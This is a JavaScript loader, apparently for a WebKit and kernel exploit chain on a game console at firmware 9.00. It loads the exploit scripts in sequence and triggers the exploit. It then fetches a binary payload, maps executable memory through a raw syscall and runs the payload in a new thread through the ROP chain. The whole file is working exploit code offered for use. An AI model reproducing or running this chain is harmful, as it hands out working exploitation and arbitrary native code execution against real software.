/* 9.00 — سلسلة webkit/kexploit ثم pthread_create */
(function (w) {
  function loadSeq(list, done) {
    var i = 0;
    function next() {
      if (i >= list.length) { done(); return; }
      var s = document.createElement("script");
      s.src = list[i++];
      s.onload = next;
      s.onerror = function () { done(); };
      document.head.appendChild(s);
    }
    next();
  }
  w.MK_INIT = function (done) {
    w.jbdone = function () { done(); };
    loadSeq(["int64.js", "rop.js", "kexploit.js", "webkit.js"], function () {
      if (typeof w.poc !== "function") { return; }
      try { w.poc(); } catch (e) { }
    });
  };
  w.MK_SEND = function (file, label, done) {
    if (!w.chain || !w.p) { done(false); return; }
    var req = new XMLHttpRequest();
    req.responseType = "arraybuffer";
    req.open("GET", file);
    req.onreadystatechange = function () {
      if (req.readyState !== 4) { return; }
      if (req.status && req.status !== 200) { done(false); return; }
      try {
        var PLD = req.response;
        var buf = w.chain.syscall(477, 0, PLD.byteLength * 4, 7, 0x1002, -1, 0);
        var pl = w.p.array_from_address(buf, PLD.byteLength * 4);
        var pad = 4 - (req.response.byteLength % 4) % 4;
        var tmp = new Uint8Array(req.response.byteLength + pad);
        tmp.set(new Uint8Array(req.response), 0);
        pl.set(new Uint32Array(tmp.buffer), 0);
        var pthread = w.p.malloc(0x10);
        w.chain.call(w.libKernelBase.add32(w.OFFSET_lk_pthread_create), pthread, 0, buf, 0);
        done(true);
      } catch (e) { done(false); }
    };
    req.send();
  };
})(window);
